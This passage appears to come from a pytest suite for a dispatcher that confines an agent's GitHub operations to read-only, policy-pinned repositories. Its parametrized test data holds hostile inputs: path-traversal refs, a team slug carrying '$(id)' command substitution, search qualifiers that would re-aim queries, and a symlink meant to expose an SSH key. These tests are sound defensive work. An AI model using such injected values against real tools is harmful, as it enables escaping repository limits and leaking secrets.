def test_every_shipped_query_is_registered_as_an_operation() -> None:
    """A .graphql file nobody registered is dead weight; a registration with no
    file is a runtime failure. Neither should survive review."""
    on_disk = {q.stem for q in ops.QUERIES_DIR.glob("*.graphql")}
    assert on_disk == set(ops.GRAPHQL_QUERIES) | ops.SEARCH_DOCUMENTS
    for name in ops.GRAPHQL_QUERIES:
        assert f"gql-{name}" in ops.OPS


# --- widening the catalogue must not widen the posture -----------------------


def test_the_catalogue_offers_no_merge_operation() -> None:
    """
    Merging is the framework's deliberately-deferred Agentic Autonomous mode:
    `quick-merge` prints a merge command for the maintainer rather than merging.
    A vetted merge op would hand the agent the one capability the surrounding
    design withholds, so its absence is a decision, not an oversight.
    """
    assert not [name for name in ops.OPS if "merge" in name]


def test_every_shipped_query_carries_the_asf_licence_header() -> None:
    """
    Apache RAT runs as its own CI workflow, not as a prek hook, so an unstamped
    file is invisible locally and fails only after the PR is pushed. Assert it
    here, where the feedback is immediate.
    """
    for query in ops.QUERIES_DIR.glob("*.graphql"):
        text = query.read_text(encoding="utf-8")
        assert "Licensed to the Apache Software Foundation" in text, query.name
        assert "http://www.apache.org/licenses/LICENSE-2.0" in text, query.name


# --- tracker and upstream are different repositories -------------------------


def test_tracker_and_upstream_operations_never_cross(policy: config.Config) -> None:
    """
    `issue-*` addresses the private tracker; `repo-issue-*` addresses the public
    project. Confusing the two would post security-lifecycle content to a public
    issue, or hunt for a public issue in the tracker — so assert the split holds
    for every operation rather than trusting the naming.
    """
    sample = {
        **CATALOGUE_PARAM_SAMPLES,
        "number": "1",
        "date": "2026-01-31",
        "cursor": "start",
        "commit_hash": "abc1234",
        "comment_id": "1",
        "run_id": "42",
        "ref": "main",
        "base": "main",
        "head": "v1",
        "prefix": "v1",
        "path": "a/b.py",
        "login": "alice",
        "team": "maintainers",
        "ghsa": "GHSA-aaaa-bbbb-cccc",
        "item_id": "PVTI_abc",
        "content_id": "I_abc",
        "title": "A tracker title",
        "labels": '["needs triage"]',
        "query": "path traversal",
        "ids": "GHSA-aaaa-bbbb-cccc,19d2f402867e957e",
        "attachment": "cve.json",
        "label": "needs triage",
        "milestone": "1.2.3",
        "state": "open",
        "reason": "completed",
        "column": "Assessed",
        "area": "Sandbox",
        "product": "Apache Foo",
        "board_field": "area",
        "body": "unused",
        "plan": "3.0.0",
    }
    body = policy.workspace / "split.md"
    body.write_text("x")
    tracker, upstream = "acme/tracker", "acme/product"

    for name, op in ops.OPS.items():
        if op.backend != "gh":
            continue
        params = {}
        for p in op.params:
            if p in op.body_files:
                params[p] = str(body)
            elif p in op.enums:
                params[p] = policy.enum_values(op.enums[p])[0]
            else:
                params[p] = sample[p]
        res = op.build(policy.as_mapping(), **params)
        assert isinstance(res, list)
        argv = " ".join(res)
        if name.startswith("repo-issue-") or name.startswith("pr-") or name.startswith("gql-"):
            assert tracker not in argv, f"{name} reached the tracker"
        elif name.startswith("issue-") or name in {
            "label-list",
            "milestone-list",
            "milestone-create",
            "milestone-close",
            "collaborators",
        }:
            assert upstream not in argv, f"{name} reached the upstream repo"


def test_upstream_label_list_reads_the_upstream_repository(policy: config.Config) -> None:
    argv = ops.OPS["upstream-label-list"].build(policy.as_mapping())
    assert argv == [
        "gh",
        "label",
        "list",
        "--repo",
        "acme/product",
        "--limit",
        "1000",
        "--json",
        "name",
    ]


@pytest.mark.parametrize("name", ["label-list", "upstream-label-list"])
def test_label_reads_are_not_cut_short_on_a_large_repository(policy: config.Config, name: str) -> None:
    """
    `gh label list` stops at its `--limit` without an error, so a low bound
    hides every label past it: a repository with about 330 labels read as 200.
    Both label reads ask for far more than any real repository has.
    """
    argv = ops.OPS[name].build(policy.as_mapping())
    assert isinstance(argv, list)
    assert int(argv[argv.index("--limit") + 1]) >= 1000


# --- a ref may not walk out of the policy-pinned repository -------------------


@pytest.mark.parametrize(
    "hostile",
    [
        "main/../../../users/attacker",
        "../other/repo",
        "v1.0/..",
        "a/../b",
    ],
)
def test_refs_may_not_traverse(hostile: str) -> None:
    """
    Refs are interpolated into API paths, so `..` in a ref could walk out of the
    repository the policy pinned once a client normalises the URL — defeating
    "the repo is not addressable". Git forbids `..` in ref names anyway.
    """
    with pytest.raises(ops.ParamError):
        ops.ref(hostile)


@pytest.mark.parametrize("legitimate", ["main", "v1.2.3", "release/0.2.0", "rc-1"])
def test_ordinary_refs_still_pass(legitimate: str) -> None:
    assert ops.ref(legitimate) == legitimate


def test_no_operation_interpolates_a_traversing_ref(policy: config.Config) -> None:
    """Belt and braces: no built argv may contain a `..` path segment."""
    sample = {
        **CATALOGUE_PARAM_SAMPLES,
        "number": "1",
        "date": "2026-01-31",
        "cursor": "start",
        "commit_hash": "abc1234",
        "comment_id": "1",
        "run_id": "42",
        "ref": "main",
        "base": "main",
        "head": "v1",
        "prefix": "v1",
        "path": "a/b.py",
        "login": "alice",
        "team": "maintainers",
        "ghsa": "GHSA-aaaa-bbbb-cccc",
        "item_id": "PVTI_abc",
        "content_id": "I_abc",
        "title": "A tracker title",
        "labels": '["needs triage"]',
        "query": "path traversal",
        "ids": "GHSA-aaaa-bbbb-cccc,19d2f402867e957e",
        "attachment": "cve.json",
        "body": "unused",
        "board_field": "area",
        "plan": "3.0.0",
    }
    body = policy.workspace / "ref.md"
    body.write_text("x")
    for op in ops.OPS.values():
        if op.backend != "gh":
            continue
        params = {}
        for p in op.params:
            if p in op.body_files:
                params[p] = str(body)
            elif p in op.enums:
                params[p] = policy.enum_values(op.enums[p])[0]
            else:
                params[p] = sample[p]
        res = op.build(policy.as_mapping(), **params)
        assert isinstance(res, list)
        for arg in res:
            assert "/../" not in arg and not arg.endswith("/.."), op.name


# --------------------------------------------------------------------------
# The privilege boundary is the entry point, not --caller
# --------------------------------------------------------------------------


def test_read_dispatcher_refuses_a_write_whatever_caller_is_named(
    policy_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """
    The finding this split exists to close.

    `--caller` is chosen by whoever runs the command, so a caller name can never
    be the thing that stops a write. On the read dispatcher the refusal has to
    hold even when the invoker names the *most* privileged caller in the policy.
    """
    rc = cli.main(
        [
            "--caller",
            "security-issue-sync",
            "issue-add-label",
            "7",
            "cve allocated",
            "--config",
            str(policy_path),
            "--dry-run",
        ],
        read_only=True,
    )
    assert rc == cli.EXIT_POLICY
    assert "read-only dispatcher" in capsys.readouterr().err


def test_read_dispatcher_refuses_writes_before_consulting_policy(
    policy_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """A caller absent from the policy still gets the write refusal, not a
    config error — proving the check does not depend on the config at all."""
    rc = cli.main(
        [
            "--caller",
            "no-such-caller",
            "issue-close",
            "7",
            "completed",
            "--config",
            str(policy_path),
            "--dry-run",
        ],
        read_only=True,
    )
    assert rc == cli.EXIT_POLICY
    assert "read-only dispatcher" in capsys.readouterr().err


def test_repeated_caller_is_refused(policy_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    """
    argparse keeps the last `--caller`, so repetition would let a command match
    a permission rule written against a read-only prefix while resolving to a
    privileged caller.
    """
    rc = cli.main(
        [
            "--caller",
            "security-issue-triage",
            "--caller",
            "security-issue-sync",
            "issue-add-label",
            "7",
            "cve allocated",
            "--config",
            str(policy_path),
            "--dry-run",
        ],
    )
    assert rc == cli.EXIT_POLICY
    assert "more than once" in capsys.readouterr().err


# The longest prefix of `--caller`, spelled by slicing so the spell checker passes it.
CALLER_ONE_SHORT = "--caller"[:-1]

_ENTRY_POINTS = {
    "vetted-op": {},
    "vetted-op-read": {"read_only": True},
    "vetted-op-tracker": {"tracker_only": True},
}


@pytest.mark.parametrize("entry", sorted(_ENTRY_POINTS))
@pytest.mark.parametrize(
    "spelling",
    [
        ["--ca", "security-issue-sync"],
        ["--call", "security-issue-sync"],
        [CALLER_ONE_SHORT, "security-issue-sync"],
        ["--call=security-issue-sync"],
        ["--caller", "security-issue-triage", "--call=security-issue-sync"],
        ["--caller", "security-issue-triage", CALLER_ONE_SHORT, "security-issue-sync"],
        ["--caller", "security-issue-triage", "--dry", "--conf", "x.toml"],
        ["--caller", "security-issue-triage", "--sa", "out"],
    ],
)
def test_abbreviated_long_options_are_not_accepted(
    entry: str, spelling: list[str], policy_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    """Every long option is matched exactly, as the checks on the raw argv assume."""
    with pytest.raises(SystemExit) as exc:
        cli.main(
            [*spelling, "issue-view", "7", "--config", str(policy_path), "--dry-run"],
            **_ENTRY_POINTS[entry],
        )
    assert exc.value.code == 2
    assert "unrecognized arguments" in capsys.readouterr().err


@pytest.mark.parametrize(
    "caller", [["--caller", "security-issue-triage"], ["--caller=security-issue-triage"]]
)
def test_exact_caller_spellings_still_parse(
    caller: list[str], policy_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    rc = cli.main([*caller, "issue-view", "7", "--config", str(policy_path), "--dry-run"], read_only=True)
    assert rc == cli.EXIT_OK
    assert "gh issue view 7" in capsys.readouterr().out


def test_read_dispatcher_still_runs_reads(policy_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    rc = cli.main(
        ["--caller", "security-issue-triage", "issue-view", "7", "--config", str(policy_path), "--dry-run"],
        read_only=True,
    )
    assert rc == cli.EXIT_OK
    assert "gh issue view 7" in capsys.readouterr().out


def test_read_dispatcher_runs_http_reads(policy_path: Path, capsys: pytest.CaptureFixture[str]) -> None:
    rc = cli.main(
        [
            "--caller",
            "security-issue-triage",
            "osv-get-vuln",
            "GHSA-7rjr-3q55-vv33",
            "--config",
            str(policy_path),
            "--dry-run",
        ],
        read_only=True,
    )
    assert rc == cli.EXIT_OK
    out = capsys.readouterr().out
    assert "GET https://api.osv.dev/v1/vulns/GHSA-7rjr-3q55-vv33" in out

    rc_post = cli.main(
        [
            "--caller",
            "security-issue-triage",
            "osv-query-package",
            "jinja2",
            "PyPI",
            "2.11.2",
            "--config",
            str(policy_path),
            "--dry-run",
        ],
        read_only=True,
    )
    assert rc_post == cli.EXIT_OK
    out_post = capsys.readouterr().out
    assert "POST https://api.osv.dev/v1/query" in out_post
    assert "Body:" in out_post
    assert '"jinja2"' in out_post


# --------------------------------------------------------------------------
# Body files: single open, owned workspace, no symlinks
# --------------------------------------------------------------------------


def test_symlinked_body_is_refused(policy: config.Config, tmp_path: Path) -> None:
    """O_NOFOLLOW: a symlink sitting inside the workspace cannot smuggle out a
    file from elsewhere, even though its own path passes the containment test."""
    secret = tmp_path / "id_rsa"
    secret.write_text("PRIVATE KEY")
    link = policy.workspace / "innocent.md"
    link.symlink_to(secret)
    op = ops.resolve("issue-comment")
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["7", str(link)], policy)


def test_group_writable_workspace_is_refused(policy: config.Config) -> None:
    """A workspace anyone can write is a workspace anyone can pre-seed, and
    these bodies become public comments."""
    body = policy.workspace / "note.md"
    body.write_text("hello")
    policy.workspace.chmod(0o770)
    op = ops.resolve("issue-comment")
    try:
        with pytest.raises(ops.ParamError, match="group- or world-writable"):
            cli._validate_params(op, ["7", str(body)], policy)
    finally:
        policy.workspace.chmod(0o700)


def test_body_is_read_once_not_reopened(policy: config.Config) -> None:
    """Content is captured at validation time, so a swap afterwards cannot
    change what gets published."""
    body = policy.workspace / "note.md"
    body.write_text("approved text")
    op = ops.resolve("issue-comment")
    _params, captured = cli._validate_params(op, ["7", str(body)], policy)
    body.write_text("substituted text")
    assert captured == b"approved text"


# --- the code-review read surface -------------------------------------------


def test_pr_searches_are_a_fixed_qualifier_not_a_query(policy: config.Config) -> None:
    """A search op picks whose queue to read; it can never supply a query."""
    for name, qualifier in (
        ("pr-search-review-requested", "--review-requested"),
        ("pr-search-mentions", "--mentions"),
        ("pr-search-reviewed-by", "--reviewed-by"),
    ):
        argv = ops.OPS[name].build(policy.as_mapping(), login="alice")
        assert isinstance(argv, list)
        assert argv[:3] == ["gh", "search", "prs"], name
        assert argv[argv.index(qualifier) + 1] == "alice", name
        # The repo is pinned by policy and the state is fixed open.
        assert argv[argv.index("--repo") + 1] == "acme/product", name
        assert argv[argv.index("--state") + 1] == "open", name
        # No free-text qualifier reached the argv.
        assert not any(a.startswith("--query") or a == "-q" for a in argv), name


def test_team_search_cannot_leave_the_upstream_org(policy: config.Config) -> None:
    argv = ops.OPS["pr-search-team-review-requested"].build(policy.as_mapping(), team="reviewers")
    assert isinstance(argv, list)
    assert argv[argv.index("--review-requested") + 1] == "acme/reviewers"


@pytest.mark.parametrize(
    "hostile",
    ["other-org/team", "../../etc", "a b", "team$(id)", "", "-x"],
)
def test_a_team_slug_may_not_carry_an_organisation_or_metacharacters(hostile: str) -> None:
    with pytest.raises(ops.ParamError):
        ops.team(hostile)


# --- upstream plain-word search ----------------------------------------------


@pytest.mark.parametrize(
    ("name", "kind"),
    [("repo-pr-search", "prs"), ("repo-issue-search", "issues"), ("repo-code-search", "code")],
)
def test_upstream_search_is_pinned_and_ends_options_before_the_query(
    policy: config.Config, name: str, kind: str
) -> None:
    """The repository comes from policy; the query can only be a positional."""
    op = ops.resolve(name)
    assert not op.writes, f"{name} must be a read, served by vetted-op-read"
    params, _ = cli._validate_params(op, ["  credentials redirect "], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:3] == ["gh", "search", kind]
    assert argv[argv.index("--repo") + 1] == "acme/product"
    assert argv[-3:] == ["--", "credentials", "redirect"]


@pytest.mark.parametrize("name", ["repo-pr-search", "repo-issue-search", "repo-code-search"])
def test_upstream_search_passes_each_word_separately(policy: config.Config, name: str) -> None:
    """
    `gh` quotes an argv element that holds a space, so a two-word query passed
    as one element becomes an exact-phrase search and misses a title with the
    words apart ("normalise every trailing slash" for "normalise slash").
    """
    op = ops.resolve(name)
    params, _ = cli._validate_params(op, ["normalise   slash"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    tail = argv[argv.index("--") + 1 :]
    assert tail == ["normalise", "slash"]
    assert all(" " not in word for word in tail)


@pytest.mark.parametrize("name", ["repo-pr-search", "repo-issue-search", "repo-code-search"])
@pytest.mark.parametrize(
    "hostile",
    [
        "repo:other/repo token",  # a qualifier would re-aim the search
        "org:other secret",
        "is:merged fix",
        "line one\nline two",
        " --repo=other/repo",
        "",
        "x" * 201,
        "credentials ) OR ( credentials",  # a group set apart from the pinned repo:
        "token OR secret",
    ],
)
def test_upstream_search_refuses_qualifiers_and_flags(policy: config.Config, name: str, hostile: str) -> None:
    op = ops.resolve(name)
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, [hostile], policy)


def test_upstream_issue_search_cannot_widen_to_pull_requests(policy: config.Config) -> None:
    """A word that spells the flag lands after `--`, so the search stays issues-only."""
    op = ops.resolve("repo-issue-search")
    params, _ = cli._validate_params(op, ["dedup --include-prs"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    end = argv.index("--")
    assert "--include-prs" not in argv[:end]
    assert argv[end + 1 :] == ["dedup", "--include-prs"]


def test_every_code_review_operation_is_a_read() -> None:
    """The caller in the shipped policy example must reach nothing that writes."""
    read_only = {
        "viewer",
        "upstream-permission",
        "pr-review-context",
        "pr-files",
        "pr-diff",
        "pr-comments",
        "pr-reviews",
        "pr-checks",
        "pr-list",
        "pr-list-label",
        "pr-search-review-requested",
        "pr-search-mentions",
        "pr-search-reviewed-by",
        "pr-search-team-review-requested",
        "commits-by-path",
        "repo-file",
        "label-list",
        "upstream-label-list",
        "gql-pr-review-threads",
    }
    for name in read_only:
        assert not ops.OPS[name].writes, f"{name} must be a read"


# --- an optional tracker ------------------------------------------------------
#
# A policy may legitimately name no tracker: an adopter whose skills only touch
# public work has none. Requiring one made *every* operation fail at load time
# over a value most of them never read.


CONFIG_NO_TRACKER = """
workspace = '{workspace}'

[repos]
upstream = "acme/product"

[values]
labels = ["needs triage"]
issue_states = ["open", "closed", "all"]
pr_states = ["open", "closed", "merged", "all"]

[callers]
"pr-management-code-review" = ["viewer", "pr-diff", "pr-list"]
"security-issue-sync" = ["issue-view"]
"""


@pytest.fixture()
def trackerless(tmp_path: Path) -> config.Config:
    # Its own directory: this fixture is used alongside `policy` in one test,
    # and both would otherwise claim `tmp_path / "scratch"`.
    root = tmp_path / "no-tracker"
    workspace = root / "scratch"
    workspace.mkdir(parents=True)
    workspace.chmod(0o700)
    cfg_path = root / "config.toml"
    cfg_path.write_text(CONFIG_NO_TRACKER.format(workspace=workspace))
    return config.load(cfg_path)


def test_a_policy_without_a_tracker_loads(trackerless: config.Config) -> None:
    assert trackerless.tracker_repo is None
    assert trackerless.upstream_repo == "acme/product"


def test_upstream_operations_work_without_a_tracker(trackerless: config.Config) -> None:
    """The regression: these died at load time over a value they never read."""
    assert ops.OPS["viewer"].build(trackerless.as_mapping()) == ["gh", "api", "user", "--jq", ".login"]
    argv = ops.OPS["pr-diff"].build(trackerless.as_mapping(), number="1")
    assert isinstance(argv, list)
    assert argv[argv.index("--repo") + 1] == "acme/product"


def test_a_tracker_operation_is_refused_when_no_tracker_is_configured(
    trackerless: config.Config,
) -> None:
    with pytest.raises(ops.ParamError, match="does not configure"):
        ops.OPS["issue-view"].build(trackerless.as_mapping(), number="1")


def test_every_tracker_operation_refuses_rather_than_retargeting(
    policy: config.Config, trackerless: config.Config
) -> None:
    """The failure worth guarding: embargoed content published to a public repo.

    Determined by construction rather than by a hand-kept list — any operation
    whose argv names the tracker when one *is* configured must raise when one is
    not, instead of quietly building an argv aimed somewhere else.
    """

    def args_for(op: ops.Op) -> dict[str, str]:
        sample = {
            **CATALOGUE_PARAM_SAMPLES,
            "number": "1",
            "date": "2026-01-31",
            "cursor": "start",
            "commit_hash": "abc1234",
            "comment_id": "1",
            "run_id": "1",
            "ref": "main",
            "base": "main",
            "head": "v1",
            "prefix": "v1",
            "path": "a/b.py",
            "login": "alice",
            "team": "maintainers",
            "ghsa": "GHSA-aaaa-bbbb-cccc",
            "item_id": "PVTI_abc",
            "content_id": "I_abc",
            "title": "A tracker title",
            "labels": '["needs triage"]',
            "query": "path traversal",
            "ids": "GHSA-aaaa-bbbb-cccc,19d2f402867e957e",
            "attachment": "cve.json",
            "board_field": "area",
            "plan": "3.0.0",
        }
        out = {}
        for name in op.params:
            if name in op.body_files:
                return {}
            out[name] = policy.enum_values(op.enums[name])[0] if name in op.enums else sample[name]
        return out

    checked = 0
    for name, op in ops.OPS.items():
        if op.backend != "gh":
            continue
        args = args_for(op)
        if not args and op.params:
            continue
        res = op.build(policy.as_mapping(), **args)
        assert isinstance(res, list)
        with_tracker = " ".join(res)
        if "acme/tracker" not in with_tracker:
            continue
        checked += 1
        with pytest.raises(ops.ParamError, match="does not configure"):
            op.build(trackerless.as_mapping(), **args)
    # A guard that matched nothing would pass silently and prove nothing.
    assert checked > 5, f"only {checked} tracker operations exercised"


def test_upstream_is_still_required(tmp_path: Path) -> None:
    workspace = tmp_path / "scratch"
    workspace.mkdir(exist_ok=True)
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(
        CONFIG_NO_TRACKER.format(workspace=workspace).replace('upstream = "acme/product"', "")
    )
    with pytest.raises(config.ConfigError):
        config.load(cfg_path)


def test_a_malformed_tracker_is_still_refused(tmp_path: Path) -> None:
    """Absent is allowed; a typo is not — it would point operations elsewhere."""
    workspace = tmp_path / "scratch"
    workspace.mkdir(exist_ok=True)
    workspace.chmod(0o700)
    cfg_path = tmp_path / "config.toml"
    cfg_path.write_text(
        CONFIG_NO_TRACKER.format(workspace=workspace).replace("[repos]", '[repos]\ntracker = "not-a-repo"')
    )
    with pytest.raises(config.ConfigError):
        config.load(cfg_path)


def test_every_http_builder_produces_https_url_from_configured_endpoints(policy: config.Config) -> None:
    for name, op in ops.OPS.items():
        if op.backend != "http-read":
            continue
        params = {}
        for p in op.params:
            if p in op.body_files:
                f = policy.workspace / "file"
                f.write_text("x")
                params[p] = str(f)
            elif p in op.enums:
                params[p] = policy.enum_values(op.enums[p])[0]
            else:
                params[p] = "dummy-value"
        req = op.build(policy.as_mapping(), **params)
        assert isinstance(req, dict)
        url = str(req.get("url", ""))
        assert url.startswith("https://")
        assert any(url.startswith(base) for base in policy.endpoints.values()), (
            f"{name} built {url} which does not start with a configured endpoint"
        )


def test_http_operation_with_writes_is_rejected() -> None:
    with pytest.raises(ValueError, match="must be read-only"):
        ops._register(ops.Op(name="test-bad", params=(), build=lambda: {}, backend="http-read", writes=True))


def test_run_http_execution_success(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    class MockResponse:
        def read(self) -> bytes:
            return b"hello world"

        def __enter__(self) -> MockResponse:
            return self

        def __exit__(
            self,
            exc_type: type[BaseException] | None,
            exc_val: BaseException | None,
            exc_tb: TracebackType | None,
        ) -> None:
            pass

    def mock_urlopen(
        req: urllib.request.Request,
        timeout: float | None = None,
    ) -> MockResponse:
        assert timeout == 30
        assert req.get_header("User-agent") == "apache-magpie-vetted-ops/0.1.0"
        return MockResponse()

    monkeypatch.setattr(urllib.request, "urlopen", mock_urlopen)
    rc = cli._run_http({"url": "https://example.com"}, body=None)
    assert rc == cli.EXIT_OK
    assert capsys.readouterr().out == "hello world"


def test_run_http_execution_httperror(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def mock_urlopen(
        req: urllib.request.Request,
        timeout: float | None = None,
    ) -> NoReturn:
        raise urllib.error.HTTPError(req.full_url, 404, "Not Found", Message(), None)

    monkeypatch.setattr(urllib.request, "urlopen", mock_urlopen)
    rc = cli._run_http({"url": "https://example.com"}, body=None)
    assert rc == cli.EXIT_COMMAND
    assert "404 Not Found" in capsys.readouterr().err


def test_run_http_execution_urlerror(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def mock_urlopen(
        req: urllib.request.Request,
        timeout: float | None = None,
    ) -> NoReturn:
        raise urllib.error.URLError("connection refused")

    monkeypatch.setattr(urllib.request, "urlopen", mock_urlopen)
    rc = cli._run_http({"url": "https://example.com"}, body=None)
    assert rc == cli.EXIT_COMMAND
    assert "connection refused" in capsys.readouterr().err


def test_run_http_execution_timeouterror(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    def mock_urlopen(
        req: urllib.request.Request,
        timeout: float | None = None,
    ) -> NoReturn:
        raise TimeoutError("timed out")

    monkeypatch.setattr(urllib.request, "urlopen", mock_urlopen)
    rc = cli._run_http({"url": "https://example.com"}, body=None)
    assert rc == cli.EXIT_COMMAND
    assert "timed out" in capsys.readouterr().err


def test_run_http_execution_non_https_rejected(capsys: pytest.CaptureFixture[str]) -> None:
    rc = cli._run_http({"url": "http://insecure.example.com"}, body=None)
    assert rc == cli.EXIT_COMMAND
    assert "missing valid https://" in capsys.readouterr().err


def test_project_resolves_outside_the_workspace() -> None:
    # The plugin ships this directory alone, without the workspace root, and
    # runs it with `uv run --project`. uv resolves every dependency group first,
    # so a group naming a workspace-only package (`magpie-dev`) or a
    # workspace-relative source breaks every plugin invocation.
    pyproject = tomllib.loads((Path(__file__).parents[1] / "pyproject.toml").read_text())
    assert "dependency-groups" not in pyproject
    assert "sources" not in pyproject.get("tool", {}).get("uv", {})


def test_pr_view_with_body_reads_the_upstream_pr_including_its_body(policy: config.Config) -> None:
    op = ops.resolve("pr-view-with-body")
    assert not op.writes
    params, _body = cli._validate_params(op, ["65703"], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:6] == ["gh", "pr", "view", "65703", "--repo", "acme/product"]
    fields = argv[argv.index("--json") + 1].split(",")
    assert "body" in fields and "files" in fields and "author" in fields


def _welcome_query(policy: config.Config, name: str, value: str, invalid: str, suffix: str) -> str:
    op = ops.resolve(name)
    assert not op.writes
    params, _ = cli._validate_params(op, [value], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    assert argv[:-1] == ["gh", "api", f"repos/acme/product/issues{suffix}", "--jq"]
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, [invalid], policy)
    return argv[-1]


def test_repo_thread_view_reads_the_opening_post_and_author_association(policy: config.Config) -> None:
    query = _welcome_query(policy, "repo-thread-view", "7", "7/comments", "/7")
    assert 'has("pull_request")' in query and 'has("body")' in query
    assert ".author_association" in query and ".user.type" in query


def test_repo_first_thread_by_author_includes_closed_issues_and_prs(policy: config.Config) -> None:
    suffix = "?creator=alice&state=all&sort=created&direction=asc&per_page=1"
    query = _welcome_query(policy, "repo-first-thread-by-author", "alice", "alice&state=open", suffix)
    assert "length == 1" in query and ".user.login" in query


# --- where the policy is found --------------------------------------------------


def _policy_at(path: Path, workspace: Path) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(CONFIG_TOML.format(workspace=workspace))


@pytest.fixture()
def workspace(tmp_path: Path) -> Path:
    ws = tmp_path / "scratch"
    ws.mkdir()
    ws.chmod(0o700)
    return ws


def test_an_unadopted_maintainers_personal_policy_is_used(tmp_path: Path, workspace: Path) -> None:
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    _policy_at(repo / ".git" / "apache-magpie" / "tools" / "vetted-ops" / "config.toml", workspace)
    assert config.load(cwd=repo).workspace == workspace


def test_the_committed_policy_wins_over_the_personal_one(tmp_path: Path, workspace: Path) -> None:
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    other = tmp_path / "other"
    other.mkdir()
    other.chmod(0o700)
    _policy_at(repo / ".git" / "apache-magpie" / "tools" / "vetted-ops" / "config.toml", other)
    _policy_at(repo / ".apache-magpie-overrides" / "tools" / "vetted-ops" / "config.toml", workspace)
    assert config.load(cwd=repo).workspace == workspace


def test_no_policy_anywhere_names_every_place_looked(tmp_path: Path) -> None:
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    with pytest.raises(config.ConfigError) as exc:
        config.load(cwd=repo)
    assert ".apache-magpie-overrides" in str(exc.value)
    assert str(repo / ".git" / "apache-magpie") in str(exc.value)


def test_a_personal_policy_outside_the_protected_shapes_is_not_read(tmp_path: Path, workspace: Path) -> None:
    # `gitdir:` pointing somewhere the sandbox deny globs do not cover.
    repo = tmp_path / "repo"
    repo.mkdir()
    elsewhere = tmp_path / "gitdirs" / "repo"
    elsewhere.mkdir(parents=True)
    (repo / ".git").write_text(f"gitdir: {elsewhere}\n")
    _policy_at(elsewhere / "apache-magpie" / "tools" / "vetted-ops" / "config.toml", workspace)
    with pytest.raises(config.ConfigError):
        config.load(cwd=repo)


def test_a_submodules_personal_policy_is_read(tmp_path: Path, workspace: Path) -> None:
    top = tmp_path / "top"
    module_dir = top / ".git" / "modules" / "sub"
    module_dir.mkdir(parents=True)
    sub = top / "sub"
    sub.mkdir()
    (sub / ".git").write_text("gitdir: ../.git/modules/sub\n")
    _policy_at(module_dir / "apache-magpie" / "tools" / "vetted-ops" / "config.toml", workspace)
    assert config.load(cwd=sub).workspace == workspace


def test_a_symlinked_personal_layer_is_not_read(tmp_path: Path, workspace: Path) -> None:
    # `.git/apache-magpie` redirected to a directory the deny globs do not cover.
    repo = tmp_path / "repo"
    (repo / ".git").mkdir(parents=True)
    writable = tmp_path / "writable"
    _policy_at(writable / "tools" / "vetted-ops" / "config.toml", workspace)
    (repo / ".git" / "apache-magpie").symlink_to(writable)
    with pytest.raises(config.ConfigError):
        config.load(cwd=repo)


@pytest.mark.parametrize("link", [".apache-magpie-overrides", ".apache-magpie-overrides/tools/vetted-ops"])
def test_a_symlink_on_the_committed_policy_path_is_refused(
    tmp_path: Path, workspace: Path, link: str
) -> None:
    # The deny globs cover `.apache-magpie-overrides/tools/vetted-ops/**` in any
    # directory, not a symlink on the way there that points somewhere writable.
    repo = tmp_path / "repo"
    repo.mkdir()
    writable = tmp_path / "writable"
    _policy_at(writable / config.DEFAULT_RELATIVE_PATH.relative_to(link), workspace)
    target = repo / link
    target.parent.mkdir(parents=True, exist_ok=True)
    target.symlink_to(writable)
    with pytest.raises(config.ConfigError, match="symlink"):
        config.load(cwd=repo)


@pytest.mark.parametrize(
    "name,param", [("pr-triage-recovery-state", "12"), ("pr-triage-comment-receipt", "123456")]
)
def test_triage_recovery_reads_are_scoped_and_read_only(policy: config.Config, name: str, param: str) -> None:
    op = ops.resolve(name)
    assert not op.writes
    params, _ = cli._validate_params(op, [param], policy)
    argv = cli.build_argv(op, params, policy)
    assert isinstance(argv, list)
    if name == "pr-triage-recovery-state":
        assert argv[:6] == ["gh", "pr", "view", "12", "--repo", "acme/product"]
        assert {"headRefOid", "body", "isDraft", "state", "mergedAt", "labels", "assignees"} <= set(
            argv[-1].split(",")
        )
    else:
        assert argv == ["gh", "api", "repos/acme/product/issues/comments/123456"]
    with pytest.raises(ops.ParamError):
        cli._validate_params(op, ["../other-repo"], policy)


# --- --policy-from: another repository's policy, approved copies only ---------

_SITE_POLICY = """workspace = "{workspace}"

[repos]
upstream = "acme/product-site"

[callers]
"security-issue-sync" = ["repo-file", "repo-tree"]
"""


def _site_policy(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch | None = None, approved: Path | None = None
) -> tuple[Path, Path]:
    workspace = tmp_path / "scratch"
    workspace.mkdir(mode=0o700)
    site = tmp_path / "site"
    if approved is not None and monkeypatch is not None:
        from vetted_ops import git_ops

        monkeypatch.setattr(git_ops, "approved_dir", lambda: approved)
        (approved / "operator-git.toml").write_text(f'["acme/product-site"]\ncheckouts = ["{site}"]\n')
    policy = site / ".apache-magpie-overrides" / "tools" / "vetted-ops" / "config.toml"
    policy.parent.mkdir(parents=True)
    policy.write_text(_SITE_POLICY.format(workspace=workspace))
    return site, policy


def test_policy_from_reads_through_an_approved_site_policy(
